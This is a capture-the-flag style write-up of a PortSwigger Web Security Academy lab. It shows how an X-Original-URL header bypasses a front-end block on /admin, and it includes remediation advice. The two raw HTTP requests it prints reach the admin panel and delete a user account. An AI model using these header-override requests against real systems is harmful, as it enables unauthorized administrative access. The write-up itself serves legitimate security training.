<img width="1917" height="1140" alt="3" src="https://github.com/user-attachments/assets/37b6eda6-34da-4599-a0bd-55ee222f2cac" />
# Lab 03: URL-based access control can be circumvented

**Category:** Broken Access Control  
**Difficulty:** Practitioner  
**Status:** ✅ Solved

## Target
PortSwigger Web Security Academy  
https://portswigger.net/web-security/access-control/lab-url-based-access-control-can-be-circumvented

## Vulnerability
The front-end blocks direct external access to `/admin`, but the back-end framework trusts the `X-Original-URL` header to determine the route. The front-end only inspects the literal path in the request line, so an attacker can request an allowed path (e.g. `/`) while supplying `X-Original-URL: /admin`, making the back-end route the request to the admin panel and bypassing the front-end restriction.

## Steps

1. Requested `/admin` directly → blocked by the front-end with `403 Forbidden`.

2. Captured a normal `GET /` request in Burp Suite and sent it to Repeater.

3. Kept the request-line path as `/` and added the `X-Original-URL` header pointing to the admin route:

   ```
   GET / HTTP/2
   Host: LAB-ID.web-security-academy.net
   X-Original-URL: /admin
   Cookie: session=<session>
   ```
   Response: `200 OK`, full admin panel HTML returned, listing users `wiener` and `carlos` with delete links (`/admin/delete?username=carlos`).

4. To perform the delete, placed the query parameter on the real request line and kept the path override in the header:

   ```
   GET /?username=carlos HTTP/2
   Host: LAB-ID.web-security-academy.net
   X-Original-URL: /admin/delete
   Cookie: session=<session>
   ```
   Response: `302 Found`, redirecting to `/admin`.

5. Verified in the browser: lab status changed to **Solved**.

## Impact
Relying on a front-end/reverse-proxy layer to enforce path-based access control is insufficient when the back-end honors an alternate routing header. An attacker can bypass perimeter restrictions and reach admin functionality, leading to unauthorized administrative actions (here, deleting arbitrary user accounts).

## Remediation
- Enforce access control in the application layer itself; never rely solely on a front-end/proxy path block.
- Strip client-supplied routing/override headers (`X-Original-URL`, `X-Rewrite-URL`, etc.) at the edge.
- Apply defense in depth: both perimeter and application should independently enforce the same policy.

## Status: Solved ✅
